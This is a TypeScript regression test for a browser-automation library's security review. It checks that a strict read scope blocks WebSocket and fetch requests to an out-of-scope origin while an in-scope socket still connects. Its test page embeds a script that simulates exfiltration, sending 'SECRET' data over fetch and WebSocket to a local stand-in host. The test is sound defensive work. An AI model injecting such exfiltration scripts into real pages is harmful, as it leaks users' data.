/**
 * Regression tests for the 2026-12 security review, Chromium engine:
 *   F9  strict task scope (`subresources: 'read'`) covers WebSockets (p9).
 *   F16 the browser process never sees und secrets / API keys in its environment.
 */
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { createBrowser } from '../src/index.js';
import { hasChromium } from './helpers.js';

describe.skipIf(!hasChromium)('F9: strict scope and WebSockets (chromium)', () => {
  let srv: http.Server;
  let port: number;
  const hits: string[] = [];
  beforeAll(async () => {
    srv = http.createServer((q, r) => {
      hits.push(`HTTP ${q.headers.host}${q.url}`);
      r.writeHead(200, { 'content-type': 'text/html', 'access-control-allow-origin': '*' });
      r.end(`<p>hello</p><script>
        const port = location.port;
        fetch('http://localhost:' + port + '/fetch-exfil?d=1').catch(() => {});
        const ws = new WebSocket('ws://localhost:' + port + '/ws-exfil?d=SECRET'); ws.onopen = () => ws.send('data');
        const own = new WebSocket('ws://127.0.0.1:' + port + '/ws-own');
      </script>`);
    });
    srv.on('upgrade', (q, sock) => {
      hits.push(`WS ${q.headers.host}${q.url}`);
      sock.end('HTTP/1.1 400 Bad\r\n\r\n');
    });
    await new Promise<void>((r) => srv.listen(0, '127.0.0.1', () => r()));
    port = (srv.address() as AddressInfo).port;
  });
  afterAll(() => new Promise<void>((r) => srv.close(() => r())));

  it('a WebSocket outside the read scope never connects; one inside does', { timeout: 60_000 }, async () => {
    const b = await createBrowser({ engine: 'chromium', memory: false, policy: { allowPrivateNetwork: true, scope: { read: [`http://127.0.0.1:${port}`], subresources: 'read' } } });
    try {
      const p = await b.newPage();
      await p.goto(`http://127.0.0.1:${port}/`);
      const until = Date.now() + 5000;
      while (!hits.some((h) => h.startsWith('WS 127.0.0.1')) && Date.now() < until) await new Promise((r) => setTimeout(r, 100));
      await new Promise((r) => setTimeout(r, 500));
      expect(hits.filter((h) => h.includes('localhost'))).toEqual([]);
      expect(hits.some((h) => h.startsWith(`WS 127.0.0.1:${port}/ws-own`))).toBe(true);
    } finally {
      await b.close();
    }
  });
});
